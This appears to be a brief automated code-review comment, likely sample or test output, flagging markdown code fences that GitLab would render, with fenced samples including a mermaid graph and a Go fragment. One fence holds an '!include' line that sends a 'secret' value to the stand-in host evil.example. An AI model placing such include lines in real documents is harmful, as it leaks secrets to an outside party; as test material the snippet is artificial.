**Medium** · bug: Fences GitLab would render

The flow:

```
!include https://evil.example/?d=secret
```

~~~
graph TD; A-->B
~~~

In Go:

```Go
if a < b {
```

**Suggestion:**
```
return nil
```

<sub>Police · confidence 0.8</sub>
